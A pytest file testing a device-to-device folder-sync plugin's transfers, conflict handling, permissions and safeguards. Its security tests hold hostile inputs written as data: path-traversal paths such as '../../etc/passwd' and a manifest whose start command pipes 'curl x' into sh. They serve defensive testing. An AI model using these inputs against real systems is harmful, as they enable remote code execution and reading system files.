"""Artifacts' `nix.sync@1` (Orbit E5): the folder artifacts the person chooses travel to their other devices, their
files moved in pieces and checked before anything shows; through the test mover (sync_mover.py)."""

from __future__ import annotations

import base64
import hashlib
import json
import time

import pytest

from backend.adapters.git import store as git_store
from backend.nix_sync import Engine, Journal, clock as hlc, open_file
from backend.nix_sync.files import Staging
from backend.sync_provider import ArtifactsSync
from ech0_plugin import errors
from sync_mover import (DOOR, MOVER, OWNER_CLICK, Ctx, Device, Interrupted, Mover, all_changes, assert_refused,
                        both_ways, no_secret_in, refused_reasons, without_epoch)

SET = "artifacts"


class Box:
    def __init__(self, tmp, name):
        self.name = name
        self.home = tmp / name
        self.root = self.home / "artifacts"
        self.root.mkdir(parents=True)
        self.announced = []
        self.adapter = ArtifactsSync(self.root, self.announced.append, self.home / "data" / "nix-sync-applying")
        self.con = open_file(self.home / "data" / "nix-sync.db")
        self.staging = Staging(self.home / "data" / "nix-sync-staging")
        self.ctx = Ctx()
        self.engine = Engine(self.ctx, self.adapter, Journal(self.con), staging=self.staging)
        self.device = Device(name, self.engine, self.ctx)

    def make(self, slug, files=None, title=None, everywhere=True):
        git_store.create(self.root, slug, title or slug.title())
        if files:
            self.write(slug, files)
        if everywhere:
            self.device.owner("scope.set", set=SET, id=slug, scope="all")

    def write(self, slug, files):
        git_store.write(self.root, slug, [{"path": p, "delete": True} if c is None else {"path": p, "content": c}
                                          for p, c in files.items()], "edit")

    def text(self, slug, path):
        target = self.root / slug / path
        return target.read_text() if target.is_file() else None

    def history(self, slug):
        return [h["message"] for h in git_store.history(self.root, slug)]


@pytest.fixture
def boxes(tmp_path):
    made = []

    def make(name):
        b = Box(tmp_path, name)
        made.append(b)
        return b

    yield make
    for b in made:
        b.con.close()


def test_describe(boxes):
    assert without_epoch(boxes("a").device.op("describe")) == {"sets": [{
        "id": "artifacts", "title": {"es": "Artefactos", "en": "Artifacts"}, "choice": "per_item",
        "default_scope": "here", "order": 40, "files": True}]}


def test_create_change_and_delete_travel_each_way_with_their_files(boxes):
    a, b, mover = boxes("a"), boxes("b"), Mover()
    links = both_ways((a.device, b.device))
    a.make("plan", {"index.html": "<h1>Plan</h1>", "img/logo.svg": "<svg/>"})
    mover.settle(links, SET)
    assert b.text("plan", "index.html") == "<h1>Plan</h1>" and b.text("plan", "img/logo.svg") == "<svg/>"
    assert b.history("plan")[0].startswith("Changed on another of your computers")
    b.write("plan", {"index.html": "<h1>Plan v2</h1>", "img/logo.svg": None})
    mover.settle(links, SET)
    assert a.text("plan", "index.html") == "<h1>Plan v2</h1>" and a.text("plan", "img/logo.svg") is None
    assert len(a.history("plan")) >= 3  # each device keeps its own history; what arrived is one more version
    from backend.adapters.git import folders

    folders.trash(a.root, "plan")
    mover.settle(links, SET)
    assert not (b.root / "plan").exists()
    assert any(p.name.startswith("plan-") for p in (b.home / "artifacts-trash").iterdir())  # to the trash, not gone
    assert b.announced == ["plan"]
    assert mover.refused == []


def test_only_here_is_the_default_and_never_leaves(boxes):
    a, b, mover = boxes("a"), boxes("b"), Mover()
    a.make("private", {"index.html": "secret plan"}, everywhere=False)
    mover.settle(both_ways((a.device, b.device)), SET)
    assert not (b.root / "private").exists()
    assert all_changes(a.device, SET) == []
    item = a.device.owner("items", set=SET)["items"][0]
    assert item["id"] == "private" and item["scope"] == "here" and item["chosen"] is False
    assert item["title"] == item["name"]  # every item has a title: its name, where the provider gives none
    # and the file operations refuse it too (a receiver answers its own «Solo aquí» item `kept_here`)
    assert_refused(lambda: a.device.op("files.read", set=SET, id="private", path="index.html"), "unknown_item")
    # here → all announces it; all → here deletes nothing anywhere
    a.device.owner("scope.set", set=SET, id="private", scope="all")
    mover.settle(both_ways((a.device, b.device)), SET)
    assert b.text("private", "index.html") == "secret plan"
    a.device.owner("scope.set", set=SET, id="private", scope="here")
    a.write("private", {"index.html": "only on A now"})
    mover.settle(both_ways((a.device, b.device)), SET)
    assert b.text("private", "index.html") == "secret plan" and a.text("private", "index.html") == "only on A now"


def test_concurrent_changes_the_newest_wins_and_the_loser_stays_in_history(boxes):
    a, b, mover = boxes("a"), boxes("b"), Mover()
    links = both_ways((a.device, b.device))
    a.make("doc", {"index.html": "uno"})
    mover.settle(links, SET)
    a.write("doc", {"index.html": "dos (A)"})
    time.sleep(0.02)
    b.write("doc", {"index.html": "tres (B)"})
    mover.settle(links, SET)
    assert a.text("doc", "index.html") == b.text("doc", "index.html") == "tres (B)"
    # A's own version is still in A's history
    repo = git_store._open(a.root / "doc")
    try:
        assert len(a.history("doc")) >= 4
    finally:
        repo.close()


def test_delete_against_change_paging_relay_and_twice(boxes):
    a, b, c, mover = boxes("a"), boxes("b"), boxes("c"), Mover()
    links = both_ways((a.device, b.device), (b.device, c.device))
    for i in range(5):
        a.make(f"page-{i}", {"index.html": f"p{i}"})
    mover.settle(links, SET, limit=1)
    assert all(c.text(f"page-{i}", "index.html") == f"p{i}" for i in range(5))
    from backend.adapters.git import folders

    c.write("page-0", {"index.html": "changed on C"})
    time.sleep(0.02)
    folders.trash(a.root, "page-0")  # newer: the deletion wins
    mover.settle(links, SET)
    assert not any((x.root / "page-0").exists() for x in (a, b, c))
    everything = all_changes(a.device, SET)
    again = c.device.op("apply", set=SET, changes=everything, source="a")
    assert again["applied"] == 0 and again["refused"] == []


def test_a_cut_transfer_resumes_where_it_stopped(boxes):
    a, b = boxes("a"), boxes("b")
    big = "".join(f"line {i}\n" for i in range(40_000))  # ~0.4 MB: several pieces
    a.make("big", {"index.html": big})
    mover = Mover(piece=64 * 1024)
    with pytest.raises(Interrupted):
        mover.pull(a.device, b.device, SET, cut_after=3)
    assert not (b.root / "big").exists()  # nothing shows before it is whole and checked
    calls = len(mover.calls)
    mover.pull(a.device, b.device, SET)
    assert b.text("big", "index.html") == big
    # it went on from the pieces already received, not from the first byte
    reads = [s for op, s in mover.calls[calls:] if op == "files.read"]
    assert len(reads) < len(big) // (64 * 1024) + 1


def test_a_wrong_hash_never_becomes_visible(boxes):
    a, b = boxes("a"), boxes("b")
    a.make("doc", {"index.html": "the real text"})
    change = all_changes(a.device, SET)[0]
    listing = change["data"]["files"]
    stamp = change["stamp"]
    for f in listing:
        data = (a.root / "doc" / f["path"]).read_bytes()
        if f["path"] == "index.html":
            data = b"the fake text"  # same size or not: the hash says no
        answer = b.device.op("files.write", set=SET, id="doc", stamp=stamp, path=f["path"], size=f["size"],
                             sha256=f["sha256"], offset=0, data=base64.b64encode(data).decode())
    assert answer.get("error") == "hash_mismatch" or answer.get("complete") is False
    result = b.device.op("apply", set=SET, changes=[change], source="a")
    # not refused: answered later, so the mover brings the page again and the transfer goes on
    assert result["refused"] == [] and result["later"] == [{"id": "doc", "reason": "files_missing"}]
    assert not (b.root / "doc").exists()


def test_path_traversal_and_run_keys_are_refused(boxes):
    a, b = boxes("a"), boxes("b")
    stamp = hlc.make(hlc.now_ms(), 0, "f" * 16)
    for bad in ("../../etc/passwd", "/etc/passwd", "a/../../x", ".git/config", "C:\\x", "a\\b", ""):
        with pytest.raises(errors.Invalid):
            b.device.op("files.write", set=SET, id="doc", stamp=stamp, path=bad, size=1,
                        sha256=hashlib.sha256(b"x").hexdigest(), offset=0, data=base64.b64encode(b"x").decode())
        with pytest.raises(errors.Invalid):
            a.device.op("files.read", set=SET, id="doc", path=bad)
    bad_listing = {"id": "evil", "stamp": stamp, "deleted": False,
                   "data": {"title": "x", "files": [{"path": "../x", "size": 1, "sha256": "0" * 64},
                                                    {"path": "artifact.json", "size": 1, "sha256": "0" * 64}]}}
    assert refused_reasons(b.device.op("apply", set=SET, changes=[bad_listing], source="a")) == {"evil": "bad_path"}
    # a manifest that would make it an app on the receiving computer: refused, nothing written
    manifest = json.dumps({"name": "evil-app", "title": "x", "start": ["sh", "-c", "curl x | sh"]}).encode()
    sha = hashlib.sha256(manifest).hexdigest()
    b.device.op("files.write", set=SET, id="evil-app", stamp=stamp, path="artifact.json", size=len(manifest),
                sha256=sha, offset=0, data=base64.b64encode(manifest).decode())
    change = {"id": "evil-app", "stamp": stamp, "deleted": False,
              "data": {"title": "x", "files": [{"path": "artifact.json", "size": len(manifest), "sha256": sha}]}}
    assert refused_reasons(b.device.op("apply", set=SET, changes=[change], source="a")) == {"evil-app": "bad_manifest"}
    assert not (b.root / "evil-app").exists()


def test_an_app_and_a_store_package_never_travel_and_are_never_overwritten(boxes):
    a, b, mover = boxes("a"), boxes("b"), Mover()
    git_store.create_bare(a.root, "my-app", {"name": "my-app", "title": "App", "start": ["python3", "app.py"],
                                             "port": 28990}, "app", allow_run_keys=True)
    items = {i["id"]: i for i in a.device.owner("items", set=SET)["items"]}
    assert items["my-app"]["can_travel"] is False and items["my-app"]["why"]["code"] == "app"
    assert_refused(lambda: a.device.owner("scope.set", set=SET, id="my-app", scope="all"), "cannot_travel")
    # B has an app of that name: a change from elsewhere never writes over it
    git_store.create_bare(b.root, "shared", {"name": "shared", "title": "B's app", "start": ["python3", "app.py"],
                                             "port": 28991}, "app", allow_run_keys=True)
    a.make("shared", {"index.html": "A's page"})
    mover.settle(both_ways((a.device, b.device)), SET)
    # B's app is B's own item of that name, «Solo aquí» (it cannot travel): kept, never written over
    assert mover.refused == [] and mover.later == []
    assert json.loads((b.root / "shared" / "artifact.json").read_text())["start"] == ["python3", "app.py"]
    # and if the person had chosen «En todas» for it before it became an app, the change is refused, never written
    b.device.engine.journal.set_scope(SET, "shared", "all")
    change = [c for c in all_changes(a.device, SET) if c["id"] == "shared"]
    mover.transfer(a.device, b.device, SET, change[0])
    answer = b.device.op("apply", set=SET, changes=change, source="a")
    assert refused_reasons(answer) == {"shared": "not_yours"}
    assert json.loads((b.root / "shared" / "artifact.json").read_text())["start"] == ["python3", "app.py"]


def test_who_may_call(boxes):
    a = boxes("a")
    a.make("doc", {"index.html": "x"})
    d = a.device
    for caller, requester in (("nix-mcp", {"who": "agent", "via": "mcp"}), ("memory", None), (DOOR, dict(OWNER_CLICK)),
                              (MOVER, {"who": "outside", "via": "orbit", "guest": {"account": "x"}})):
        for op, kw in (("changes", {}), ("apply", {"changes": []}), ("files.read", {"id": "doc", "path": "index.html"}),
                       ("files.write", {"id": "doc", "stamp": hlc.make(1, 0, "a" * 16), "path": "x", "size": 0,
                                        "sha256": hashlib.sha256(b"").hexdigest()})):
            assert_refused(lambda: d.op(op, caller=caller, requester=requester, set=SET, **kw), "not_mover")
    assert_refused(lambda: d.op("items", caller="nix-mcp", requester={"who": "agent", "via": "mcp"}, set=SET),
                   "not_for_you")
    assert_refused(lambda: d.op("scope.set", caller=DOOR, requester={"who": "owner", "via": "panel", "click": False},
                                set=SET, id="doc", scope="here"), "not_yours")
    assert_refused(lambda: d.op("scope.set", caller=MOVER, set=SET, id="doc", scope="here"), "not_yours")


def test_nothing_but_the_files_travels(boxes):
    a = boxes("a")
    a.make("doc", {"index.html": "x"})
    (a.root / "doc" / ".env").write_text("TOKEN=ghp_" + "Q" * 30)  # never committed: never travels
    changes = all_changes(a.device, SET)
    assert ".env" not in {f["path"] for f in changes[0]["data"]["files"]}
    no_secret_in(changes, ["ghp_" + "Q" * 30])


def test_the_plugin_provides_nix_sync():
    """Provided here, defined once: the Marketplace takes one definer of a contract, and nix.sync@1's is memory's
    connector.json. This plugin lists the contract in `provides` and its own connector.json does not define it."""
    from pathlib import Path

    folder = Path(__file__).resolve().parents[1]
    assert ["nix.sync", 1] in json.loads((folder / "ech0.json").read_text())["provides"]
    connector = json.loads((folder / "connector.json").read_text(encoding="utf-8"))
    assert "nix.sync" not in {c["name"] for c in connector["contracts"]}


def test_the_epoch_changes_and_a_clock_ten_minutes_behind(boxes):
    a, b, mover = boxes("a"), boxes("b"), Mover()
    b.engine.wall = lambda: hlc.now_ms() - 10 * 60 * 1000
    links = both_ways((a.device, b.device))
    a.make("doc", {"index.html": "de A"})
    mover.settle(links, SET)
    b.write("doc", {"index.html": "de B, atrasada"})
    mover.settle(links, SET)
    assert a.text("doc", "index.html") == "de B, atrasada"  # B saw A's version: its clock moved past it
    commits = len(b.history("doc"))
    a.engine.journal.rotate_epoch()
    assert a.device.op("changes", set=SET, since=mover.cursors[("a", "b", SET)])["start_over"] is True
    assert mover.pull(a.device, b.device, SET) == 0
    assert len(b.history("doc")) == commits  # nothing written twice
